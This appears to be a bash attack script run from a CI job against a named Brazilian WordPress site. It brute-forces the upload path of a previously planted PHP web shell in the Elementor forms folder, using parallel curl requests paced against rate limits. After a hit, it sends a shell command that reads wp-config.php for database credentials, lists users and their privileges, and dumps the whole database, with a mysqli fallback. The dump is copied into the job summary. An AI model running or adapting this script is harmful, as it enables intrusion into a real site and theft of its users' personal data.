#!/usr/bin/env bash
# RVG LANE C v6 (sweep4) - engine SHUFFLE.
# Motivo: uniqid = sec(8hex)+usec(5hex). 61 arquivos da ancora 6b17beec nasceram na MESMA
# centesima -> usecs NUMA BANDA CONTIGUA, nao espalhados em 1M. Varredura linear 0..N caminha
# ate a banda (esperado ~500k draws). Shuffle: 1o membro da banda em ~(fatia)/(W+1) draws
# (~3-30 se a banda couber numa fatia; ~16k se for uniforme). Dominante nos dois modelos.
# Ordem de fases: anchors payload2 (?d= mysqli GARANTE o DB) primeiro, depois 6b17beec (61, v1).
# Engine: curl -Z P16 BATCH48 pacing>=2s (teto 24 req/s). Mesma geometria de fatias do v4/v5.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg"; mkdir -p "$OUT"
SUMMARY="${GITHUB_STEP_SUMMARY:-/dev/null}"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/sweep.log"; }

SLICE="${SLICE:-0}"
NSLICE="${NSLICE:-4}"
SPACE=1048576                       # 16^5 = espaco de suffixo uniqid (usec)
PER=$(( (SPACE + NSLICE - 1) / NSLICE ))
FROM=$(( SLICE * PER ))
TO=$(( FROM + PER - 1 )); (( TO > SPACE - 1 )) && TO=$(( SPACE - 1 ))
BATCH=48
PMAX=16
TBUDGET=15600                       # 260min de varredura; teto do job 290min

# payload2 primeiro (DB garantido via ?d=), ancora densa v1, vizinhos, janelas fantasma por ultimo
PHASES="6b181bf0 6b181c03 6b17beec 6b17beef 6b17beeb 6b17beed 6b17bee9 6b17beea 6b181bef 6b181bf1 6b181c02 6b181c04 6b187df7 6b187df6 6b187df5 6b187df4 6b187df3 6b187df2 6b187df1 6b1883f3 6b1883f2 6b1883f1 6b1883f0 6b1883ef 6b1883ee 6b1883ed"

HEADMODE=1
calibrate(){
  local h1 h2
  h1=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 --connect-timeout 8 -A "$UA" "${FORMS}index.php/")
  h2=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 --connect-timeout 8 -A "$UA" "${FORMS}deadbeef0.php/")
  log "calib slice=$SLICE/$NSLICE range=$FROM..$TO | existe HEAD=$h1 | ausente HEAD=$h2"
  if [[ "$h1" != "200" || "$h2" == "200" ]]; then HEADMODE=0; log "calib: HEAD nao-discriminante -> modo GET(range)"; fi
}

# $1 = arquivo de URLs completas (1/linha) -> "codigo url" no stdout
probe_batch(){
  : > "$OUT/k.cfg"
  while read -r u; do printf 'url = "%s"\n' "$u" >> "$OUT/k.cfg"; done < "$1"
  if (( HEADMODE )); then
    curl -s -Z --parallel-max "$PMAX" -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null
  else
    curl -s -Z --parallel-max "$PMAX" -K "$OUT/k.cfg" -r 0-299 --compressed --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null
  fi
}

HIT_URL=""; HIT_BODY=""
sweep_phase(){ # $1=pfx | rc: 0=HIT 1=esgotou 2=orcamento
  local pfx="$1" drawn=0
  # gera URLs da fatia inteira e embaralha UMA vez
  for (( i=FROM; i<=TO; i++ )); do printf '%s%05x.php/\n' "$FORMS$pfx" "$i"; done > "$OUT/urls_all.txt"
  if ! shuf "$OUT/urls_all.txt" > "$OUT/shuf_urls.txt" 2>/dev/null; then
    sort -R "$OUT/urls_all.txt" > "$OUT/shuf_urls.txt"
  fi
  local total=$(( TO - FROM + 1 ))
  rm -f "$OUT"/part_*
  split -l "$BATCH" -d -a 5 "$OUT/shuf_urls.txt" "$OUT/part_"
  log "phase $pfx: fatia embaralhada ($total urls em $(ls "$OUT"/part_* 2>/dev/null | wc -l) lotes)"
  for pf in "$OUT"/part_*; do
    [[ -f "$pf" ]] || break
    (( SECONDS > TBUDGET )) && { log "phase $pfx: orcamento de tempo estourado"; return 2; }
    local t1=$SECONDS
    probe_batch "$pf" | grep -E '^[0-9]{3} ' > "$OUT/res.txt"
    local dt=$(( SECONDS - t1 ))
    local bs; bs=$(wc -l < "$pf")
    drawn=$(( drawn + bs ))
    local totaln c200 c404 c000 c429 c403 c5xx coth
    totaln=$(wc -l < "$OUT/res.txt")
    c200=$(awk '$1=="200"' "$OUT/res.txt" | wc -l)
    c404=$(awk '$1=="404"' "$OUT/res.txt" | wc -l)
    c000=$(awk '$1=="000"' "$OUT/res.txt" | wc -l)
    c429=$(awk '$1=="429"' "$OUT/res.txt" | wc -l)
    c403=$(awk '$1=="403"' "$OUT/res.txt" | wc -l)
    c5xx=$(awk '$1 ~ /^5/' "$OUT/res.txt" | wc -l)
    coth=$(( totaln - c200 - c404 - c000 - c429 - c403 - c5xx ))
    if (( c200 > 0 )); then
      local c u body
      while read -r c u; do
        [[ "$c" == "200" ]] || continue
        body="$(curl -s --max-time 30 -A "$UA" "$u")"
        if [[ "$body" == *RVG-POC* ]]; then HIT_URL="$u"; HIT_BODY="$body"; log "HIT em $u (phase $pfx drawn=$drawn)"; return 0; fi
      done < "$OUT/res.txt"
    fi
    log "phase $pfx drawn=$drawn/$total ${dt}s 200=$c200 404=$c404 r000=$c000 r429=$c429 r403=$c403 r5xx=$c5xx oth=$coth"
    local min_dt=2
    (( dt < min_dt )) && sleep $(( min_dt - dt ))
  done
  return 1
}

log "=== v6 START slice=$SLICE/$NSLICE range=$FROM..$TO engine=SHUFFLE-curl-Z-P$PMAX ==="
calibrate
for pfx in $PHASES; do
  sweep_phase "$pfx"; rc=$?
  (( rc == 0 )) && break
  (( rc == 2 )) && break
done

if [[ -n "$HIT_URL" ]]; then
  printf '%s' "$HIT_BODY" > "$OUT/hit_body.txt"
  cat > "$OUT/dumpcmd.txt" <<'CEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
CEOF
  curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/dump_raw.txt"
  log "dump ?c= concluido: $(wc -c < "$OUT/dump_raw.txt") bytes"
  if ! grep -q "== DUMP ==" "$OUT/dump_raw.txt" 2>/dev/null; then
    log "dump ?c= sem == DUMP == (shell_exec/mysql ausentes?) -> fallback mysqli ?d=1"
    curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "d=1" -o "$OUT/dump_mysqli.txt"
    cp "$OUT/dump_mysqli.txt" "$OUT/dump_raw.txt"
    log "dump mysqli (fallback): $(wc -c < "$OUT/dump_mysqli.txt") bytes"
  fi
  {
    echo "## RVG v6 HIT (slice $SLICE) - $HIT_URL"
    echo '```'
    head -c 2500 "$OUT/hit_body.txt"
    echo '```'
    echo "### dump (primeiros 4000 chars)"
    echo '```sql'
    head -c 4000 "$OUT/dump_raw.txt"
    echo '```'
  } >> "$SUMMARY"
  log "===== RESUMO NO PASSO ====="
else
  log "ALLMISS slice=$SLICE (range $FROM..$TO embaralhado sem RVG-POC)"
  echo "ALLMISS slice=$SLICE range=$FROM..$TO" >> "$SUMMARY"
fi